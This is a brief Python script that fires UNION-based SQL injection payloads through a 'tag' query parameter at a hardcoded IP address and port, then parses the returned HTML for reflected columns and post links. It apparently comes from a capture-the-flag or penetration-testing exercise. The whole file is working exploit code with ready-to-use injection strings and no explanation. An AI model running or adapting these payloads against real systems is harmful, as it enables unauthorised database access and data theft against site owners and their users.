# -*- coding: utf-8 -*-
import re, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})

for tag in ["and 1=2 union select 1,0x4D4B,3,4,5,6-- -",
            "and 1=2 union select 999,0x4D4B,3,4,5,6-- -"]:
    r = S.get(BASE + "/", params={"tag": tag}, timeout=30)
    b = r.text
    print("=" * 60)
    print("TAG", tag, "len", len(b))
    i = b.find("post-title")
    print(repr(b[i - 300:i + 300]) if i > 0 else "no post-title class")
    print("--- all <a href=/?p= matches:")
    for m in re.finditer(r'<a href="/\?p=([^"]*)"[^>]*>(.*?)</a>', b, re.S):
        print("   ", repr(m.group(1)), "|", repr(m.group(2))[:80])
